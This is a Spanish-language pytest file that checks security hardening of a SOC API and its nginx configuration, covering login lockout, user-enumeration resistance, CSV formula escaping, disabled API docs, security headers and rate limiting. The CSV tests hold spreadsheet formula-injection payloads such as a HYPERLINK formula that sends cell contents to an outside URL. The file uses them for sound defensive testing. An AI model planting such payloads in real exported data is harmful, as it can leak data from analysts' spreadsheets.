"""Endurecimiento de las APIs y de nginx.

- Bloqueo temporal de la cuenta tras N fallos, también con la clave correcta, y el mismo
  comportamiento y costo exista o no el usuario.
- Celdas del CSV exportado sin fórmulas ejecutables.
- Documentación interactiva apagada por defecto y cabeceras de seguridad.

Puros, salvo el último (`integration`), que prueba el bloqueo contra PostgreSQL.
"""

from __future__ import annotations

import asyncio
import csv
import io
import re
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest
from fastapi import HTTPException
from services.common.http_security import CabecerasDeSeguridad, opciones_de_documentacion
from services.soc_api import security
from services.soc_api.bloqueo import IntentosFantasma, segundos_de_bloqueo
from services.soc_api.rbac import CurrentUser
from services.soc_api.routers import alerts as alerts_router
from services.soc_api.routers import auth as auth_router

RAIZ = Path(__file__).resolve().parents[1]
AHORA = datetime(2026, 10, 10, 12, 0, tzinfo=UTC)

#: Hash barato para los dobles: `verify_password` lee las iteraciones del propio hash.
CLAVE = "clave-correcta-de-prueba"
HASH_BARATO = security.hash_password(CLAVE, iterations=1_000)


# --- Reglas puras del bloqueo ---
def test_sin_marca_o_con_marca_vencida_no_hay_bloqueo() -> None:
    assert segundos_de_bloqueo(None, AHORA) == 0
    assert segundos_de_bloqueo(AHORA - timedelta(seconds=1), AHORA) == 0
    assert segundos_de_bloqueo(AHORA, AHORA) == 0


def test_el_bloqueo_redondea_hacia_arriba() -> None:
    """Con 0,2 s por delante el bloqueo sigue vigente y `Retry-After` no puede ser 0."""
    assert segundos_de_bloqueo(AHORA + timedelta(milliseconds=200), AHORA) == 1
    assert segundos_de_bloqueo(AHORA + timedelta(seconds=90), AHORA) == 90
    assert segundos_de_bloqueo(AHORA + timedelta(seconds=90.5), AHORA) == 91


def test_un_nombre_inexistente_se_bloquea_igual_que_una_cuenta() -> None:
    fantasmas = IntentosFantasma()
    for _ in range(9):
        assert fantasmas.registrar_fallo("nadie", AHORA, maximo=10, minutos=30) is None
    assert fantasmas.segundos_de_bloqueo("nadie", AHORA) == 0

    hasta = fantasmas.registrar_fallo("nadie", AHORA, maximo=10, minutos=30)
    assert hasta == AHORA + timedelta(minutes=30)
    assert fantasmas.segundos_de_bloqueo("nadie", AHORA) == 30 * 60
    # vencido el bloqueo, el nombre vuelve a tener su tanda de intentos
    despues = AHORA + timedelta(minutes=31)
    assert fantasmas.segundos_de_bloqueo("nadie", despues) == 0
    assert fantasmas.registrar_fallo("nadie", despues, maximo=10, minutos=30) is None


def test_el_contador_de_fantasmas_esta_acotado() -> None:
    """Rociar nombres al azar no puede agotar la memoria de la API."""
    fantasmas = IntentosFantasma(tope=3)
    for nombre in ("a", "b", "c", "d"):
        fantasmas.registrar_fallo(nombre, AHORA, maximo=10, minutos=30)
    assert len(fantasmas) == 3


def test_sin_hash_igual_se_paga_el_pbkdf2(monkeypatch) -> None:
    """Un usuario inexistente no puede responder más rápido que uno real (enumeración)."""
    llamadas: list[str] = []
    original = security.verify_password

    def espia(password: str, stored: str | None) -> bool:
        llamadas.append(stored or "")
        return original(password, stored)

    monkeypatch.setattr(security, "verify_password", espia)
    monkeypatch.setattr(security, "_hash_de_relleno", lambda: HASH_BARATO)

    assert security.verify_password_parejo(CLAVE, None) is False
    assert llamadas == [HASH_BARATO], "sin hash no se verificó nada: la respuesta delata al usuario"
    assert security.verify_password_parejo(CLAVE, HASH_BARATO) is True


# --- El login con un doble de asyncpg ---
class _PgLogin:
    """Doble de asyncpg con una tabla `users` en memoria y el CASE del bloqueo."""

    def __init__(self, usuarios: dict[str, dict]) -> None:
        self.usuarios = usuarios
        self.auditoria: list[str] = []
        self.ejecutadas: list[str] = []

    def _por_id(self, uid: int) -> dict:
        return next(u for u in self.usuarios.values() if u["id"] == uid)

    async def fetchrow(self, sql: str, *args):
        if "FROM users WHERE username" in sql:
            return self.usuarios.get(args[0])
        if sql.startswith("SELECT") and "FROM users WHERE id" in sql:
            return self._por_id(args[0])
        if sql.lstrip().startswith("UPDATE users") and "RETURNING locked_until" in sql:
            uid, maximo, minutos = args
            u = self._por_id(uid)
            if u["failed_logins"] + 1 >= maximo:
                u["failed_logins"] = 0
                u["locked_until"] = datetime.now(UTC) + timedelta(minutes=minutos)
            else:
                u["failed_logins"] += 1
            return {"locked_until": u["locked_until"]}
        raise AssertionError(f"consulta no prevista: {sql}")

    async def execute(self, sql: str, *args):
        if sql.startswith("INSERT INTO audit_log"):
            self.auditoria.append(args[1])
            return "INSERT 0 1"
        self.ejecutadas.append(sql)
        if "locked_until = NULL" in sql:
            u = self._por_id(args[0])
            u["failed_logins"], u["locked_until"] = 0, None
        return "UPDATE 1"


def _usuario(**extra) -> dict:
    return {"id": 7, "username": "mtorres", "password_hash": HASH_BARATO,
            "is_active": True, "failed_logins": 0, "locked_until": None, **extra}


def _intentar(pg: _PgLogin, usuario: str, clave: str):
    body = auth_router.LoginIn(username=usuario, password=clave)
    return asyncio.run(auth_router.login(body, conn=pg))


@pytest.fixture
def login_aislado(monkeypatch):
    """Contador de fantasmas propio, hash de relleno barato y `load_user` sin tablas de roles."""
    monkeypatch.setattr(auth_router, "INTENTOS_FANTASMA", IntentosFantasma())
    monkeypatch.setattr(security, "_hash_de_relleno", lambda: HASH_BARATO)
    monkeypatch.setattr(auth_router.settings, "soc_login_max_failures", 10)
    monkeypatch.setattr(auth_router.settings, "soc_login_lockout_min", 30)

    async def _load_user(conn, username, *, auth_method="jwt"):
        return CurrentUser(id=7, username=username, segment=None, permissions={"alerts:read"})

    monkeypatch.setattr(auth_router, "load_user", _load_user)


def test_diez_fallos_bloquean_y_ni_la_clave_correcta_entra(login_aislado) -> None:
    pg = _PgLogin({"mtorres": _usuario()})
    for _ in range(10):
        with pytest.raises(HTTPException) as exc:
            _intentar(pg, "mtorres", "otra-clave")
        assert exc.value.status_code == 401
    assert "auth.account_locked" in pg.auditoria
    assert pg.usuarios["mtorres"]["locked_until"] is not None

    with pytest.raises(HTTPException) as exc:
        _intentar(pg, "mtorres", CLAVE)
    assert exc.value.status_code == 429, "la clave correcta entró durante el bloqueo"
    assert int(exc.value.headers["Retry-After"]) > 0
    assert pg.auditoria[-1] == "auth.login_locked"


def test_probar_la_clave_actual_al_cambiarla_tambien_bloquea(login_aislado) -> None:
    """Con una sesión robada, `/auth/change-password` no puede servir para adivinar la clave."""
    pg = _PgLogin({"mtorres": _usuario()})
    user = CurrentUser(id=7, username="mtorres", segment=None, permissions=set(),
                       auth_method="jwt")

    def cambiar(actual: str) -> int:
        cuerpo = auth_router.PasswordChange(current_password=actual, new_password="otra-clave-1")
        with pytest.raises(HTTPException) as exc:
            asyncio.run(auth_router.change_password(cuerpo, conn=pg, user=user))
        return exc.value.status_code

    assert [cambiar("mala") for _ in range(10)] == [400] * 10
    assert "auth.account_locked" in pg.auditoria
    assert cambiar(CLAVE) == 429, "bloqueada, tampoco sirve la clave correcta"


def test_un_nombre_inexistente_termina_igual_que_una_cuenta_real(login_aislado) -> None:
    """Mismo 401 durante los intentos y mismo 429 después: el bloqueo no delata nada."""
    pg = _PgLogin({})
    codigos = []
    for _ in range(11):
        with pytest.raises(HTTPException) as exc:
            _intentar(pg, "no-existe", "x")
        codigos.append(exc.value.status_code)
    assert codigos == [401] * 10 + [429]


def test_un_login_correcto_limpia_el_contador(login_aislado) -> None:
    pg = _PgLogin({"mtorres": _usuario(failed_logins=6)})
    out = _intentar(pg, "mtorres", CLAVE)
    assert out.access_token
    assert pg.usuarios["mtorres"]["failed_logins"] == 0
    assert any("locked_until = NULL" in sql for sql in pg.ejecutadas)


def test_un_bloqueo_vencido_no_frena(login_aislado) -> None:
    vencido = datetime.now(UTC) - timedelta(minutes=1)
    pg = _PgLogin({"mtorres": _usuario(locked_until=vencido)})
    assert _intentar(pg, "mtorres", CLAVE).access_token


def test_un_usuario_inactivo_falla_igual_que_uno_inexistente(login_aislado) -> None:
    pg = _PgLogin({"mtorres": _usuario(is_active=False)})
    with pytest.raises(HTTPException) as exc:
        _intentar(pg, "mtorres", CLAVE)
    assert exc.value.status_code == 401
    assert exc.value.detail == "usuario o contraseña incorrectos"


def test_la_migracion_0016_agrega_la_marca_de_bloqueo() -> None:
    sql = (RAIZ / "db/postgres/migrations/0016_bloqueo_de_cuenta.sql").read_text(encoding="utf-8")
    assert re.search(r"ADD COLUMN IF NOT EXISTS locked_until TIMESTAMPTZ", sql)


# --- CSV sin fórmulas ---
@pytest.mark.parametrize("peligrosa", ["=HYPERLINK(\"http://x\")", "+1", "-1+2", "@SUM(A1)",
                                       "\t=1", "\r=1"])
def test_una_celda_con_formula_queda_como_texto(peligrosa: str) -> None:
    assert alerts_router._celda_csv(peligrosa) == "'" + peligrosa


@pytest.mark.parametrize("inocua", ["10.0.0.1", "usuario::jperez", "", "2026-10-10T12:00:00"])
def test_una_celda_comun_no_se_toca(inocua: str) -> None:
    assert alerts_router._celda_csv(inocua) == inocua
    assert alerts_router._celda_csv(42) == 42


class _PgExport:
    def __init__(self, fila: dict) -> None:
        self.fila = fila

    async def fetch(self, sql: str, *args):
        return [self.fila]


def _fila_alerta(titulo: str, nodo: str) -> dict:
    t = datetime(2026, 10, 10, 12, 0, tzinfo=UTC)
    return {
        "id": 1, "created_at": t, "window_start": t, "window_end": t, "score": 0.93,
        "severity": "high", "status": "open", "title": titulo, "description": "",
        "environment": "corp", "mitre": [], "target_nodes": [nodo], "target_edges": [],
        "assigned_to": None, "auto_resolution_proposed": False, "auto_close_rule": None,
        "suppressed": False, "suppressed_reason": None, "severity_reason": None,
        "prior_alert_id": None, "occurrences": 1, "last_seen_at": None,
        "analyst_name": None, "analyst_initials": None, "team": None,
        # SLA y escalación: sin escalar
        "sla_deadline": None, "sla_breached": False, "escalated_at": None,
        "escalated_by": None, "escalated_to": None, "escalation_reason": None,
        "escalated_by_name": None, "escalated_by_initials": None,
        "escalated_to_name": None, "escalated_to_initials": None,
        # fusión: ni absorbida ni principal
        "merged_into_id": None, "merged_at": None, "merged_count": 0,
    }


def test_el_csv_exportado_no_ejecuta_lo_que_trae_la_telemetria() -> None:
    """Un usuario de SSH como `=HYPERLINK(...)` llega al título y a la IP de la alerta."""
    hostil = 'usuario::=HYPERLINK("http://x/?"&A1)'
    fila = _fila_alerta(f"=HYPERLINK — {hostil}", hostil)
    resp = asyncio.run(alerts_router.export_csv(
        status=None, severity=None, team=None, q=None, analyst=None,
        include_suppressed=False, conn=_PgExport(fila), _u=None,
    ))

    async def _cuerpo() -> str:
        return "".join([c async for c in resp.body_iterator])

    filas = list(csv.reader(io.StringIO(asyncio.run(_cuerpo()))))
    titulo, ip = filas[1][4], filas[1][7]
    assert titulo.startswith("'="), titulo
    assert ip == hostil, "una IP que no empieza con un signo de fórmula no se toca"


# --- Endurecimiento HTTP ---
def test_la_documentacion_viene_apagada() -> None:
    assert opciones_de_documentacion(False) == {
        "docs_url": None, "redoc_url": None, "openapi_url": None,
    }
    assert opciones_de_documentacion(True) == {}


def test_las_dos_apis_arrancan_sin_documentacion_por_defecto() -> None:
    from services.common.config import settings
    from services.ingest_gateway.app import app as gateway
    from services.soc_api.app import app as soc

    if settings.api_docs_enabled:  # pragma: no cover - un .env de desarrollo
        pytest.skip("API_DOCS_ENABLED=true en este entorno")
    for app in (soc, gateway):
        assert app.docs_url is None and app.redoc_url is None and app.openapi_url is None


async def _respuesta(cabeceras: list[tuple[bytes, bytes]]) -> list[tuple[bytes, bytes]]:
    enviados: list[dict] = []

    async def app(scope, receive, send):
        await send({"type": "http.response.start", "status": 200, "headers": cabeceras})
        await send({"type": "http.response.body", "body": b"{}"})

    async def receive():  # pragma: no cover - la app no lee el cuerpo
        return {"type": "http.request"}

    async def send(message):
        enviados.append(message)

    await CabecerasDeSeguridad(app)({"type": "http"}, receive, send)
    return enviados[0]["headers"]


def test_el_middleware_agrega_nosniff_y_no_store() -> None:
    cabeceras = dict(asyncio.run(_respuesta([(b"content-type", b"application/json")])))
    assert cabeceras[b"x-content-type-options"] == b"nosniff"
    assert cabeceras[b"cache-control"] == b"no-store"


def test_el_middleware_no_pisa_lo_que_declara_el_endpoint() -> None:
    cabeceras = asyncio.run(_respuesta([(b"cache-control", b"max-age=60")]))
    assert [v for k, v in cabeceras if k == b"cache-control"] == [b"max-age=60"]


NGINX = (RAIZ / "frontend" / "nginx.conf").read_text(encoding="utf-8")


def _bloques_location(conf: str) -> list[str]:
    """Cuerpo de cada `location { … }` (la config no anida llaves dentro de uno)."""
    return re.findall(r"^\s*location[^{]*\{(.*?)^\s*\}", conf, re.MULTILINE | re.DOTALL)


def test_ningun_location_declara_cabeceras_propias() -> None:
    """Un `add_header` en un `location` anula todas las cabeceras heredadas del `server`,
    incluida la CSP."""
    for cuerpo in _bloques_location(NGINX):
        assert not re.search(r"^\s*add_header\b", cuerpo, re.MULTILINE), cuerpo


def test_nginx_manda_una_csp_sin_scripts_inline() -> None:
    csp = re.search(r'add_header Content-Security-Policy "([^"]+)" always;', NGINX)
    assert csp, "falta la CSP (con `always`, para que viaje también en los errores)"
    directivas = dict(d.strip().split(" ", 1) for d in csp.group(1).split(";"))
    assert directivas["script-src"] == "'self'", "scripts sólo del mismo origen"
    assert directivas["frame-ancestors"] == "'none'"
    assert directivas["object-src"] == "'none'"
    for cabecera in ("X-Content-Type-Options", "X-Frame-Options", "Referrer-Policy"):
        assert re.search(rf"add_header {cabecera} .+ always;", NGINX), cabecera


def test_nginx_no_publica_la_documentacion_de_la_api() -> None:
    bloque = re.search(r"location ~ \^/api/\(docs\|redoc\|openapi\\\.json\)[^{]*\{([^}]*)\}", NGINX)
    assert bloque and "return 404" in bloque.group(1)


def test_nginx_limita_los_intentos_de_login_por_ip() -> None:
    assert re.search(r"limit_req_zone \$clave_login zone=login:\S+ rate=\d+r/m;", NGINX)
    api = next(c for c in _bloques_location(NGINX) if "proxy_pass" in c)
    assert re.search(r"limit_req zone=login burst=\d+ nodelay;", api)
    assert "limit_req_status 429;" in api
    # la clave sólo existe para el login: el resto de /api no cuenta
    assert re.search(r"~\^\(/api\)\?/auth/login\$\s+\$binary_remote_addr;", NGINX)


# --- El bloqueo contra PostgreSQL real ---
@pytest.mark.integration
def test_el_bloqueo_contra_postgres_real(monkeypatch) -> None:
    asyncio.run(_bloqueo_real(monkeypatch))


async def _bloqueo_real(monkeypatch) -> None:
    from services.common.clients import connect_postgres

    try:
        conn = await connect_postgres()
    except Exception as exc:  # noqa: BLE001
        pytest.skip(f"PostgreSQL no alcanzable: {exc}")
    tiene_columna = await conn.fetchval(
        "SELECT 1 FROM information_schema.columns "
        "WHERE table_name = 'users' AND column_name = 'locked_until'"
    )
    if not tiene_columna:
        await conn.close()
        pytest.skip("falta la migración 0016 (docker compose up -d postgres-init)")

    monkeypatch.setattr(auth_router, "INTENTOS_FANTASMA", IntentosFantasma())
    monkeypatch.setattr(auth_router.settings, "soc_login_max_failures", 3)
    monkeypatch.setattr(auth_router.settings, "soc_login_lockout_min", 30)
    tx = conn.transaction()
    await tx.start()
    try:
        await conn.execute(
            "INSERT INTO users (username, password_hash, full_name) VALUES ($1, $2, $3)",
            "prueba-bloqueo", HASH_BARATO, "Prueba de bloqueo",
        )
        for _ in range(3):
            with pytest.raises(HTTPException) as exc:
                await auth_router.login(
                    auth_router.LoginIn(username="prueba-bloqueo", password="mal"), conn=conn
                )
            assert exc.value.status_code == 401
        fila = await conn.fetchrow(
            "SELECT failed_logins, locked_until > now() AS bloqueada FROM users "
            "WHERE username = 'prueba-bloqueo'"
        )
        assert fila["bloqueada"] and fila["failed_logins"] == 0

        with pytest.raises(HTTPException) as exc:
            await auth_router.login(
                auth_router.LoginIn(username="prueba-bloqueo", password=CLAVE), conn=conn
            )
        assert exc.value.status_code == 429
        acciones = [
            r["action"]
            for r in await conn.fetch(
                "SELECT action FROM audit_log WHERE actor = 'prueba-bloqueo' ORDER BY id"
            )
        ]
        assert acciones == ["auth.login_failed"] * 3 + ["auth.account_locked", "auth.login_locked"]
    finally:
        await tx.rollback()
        await conn.close()
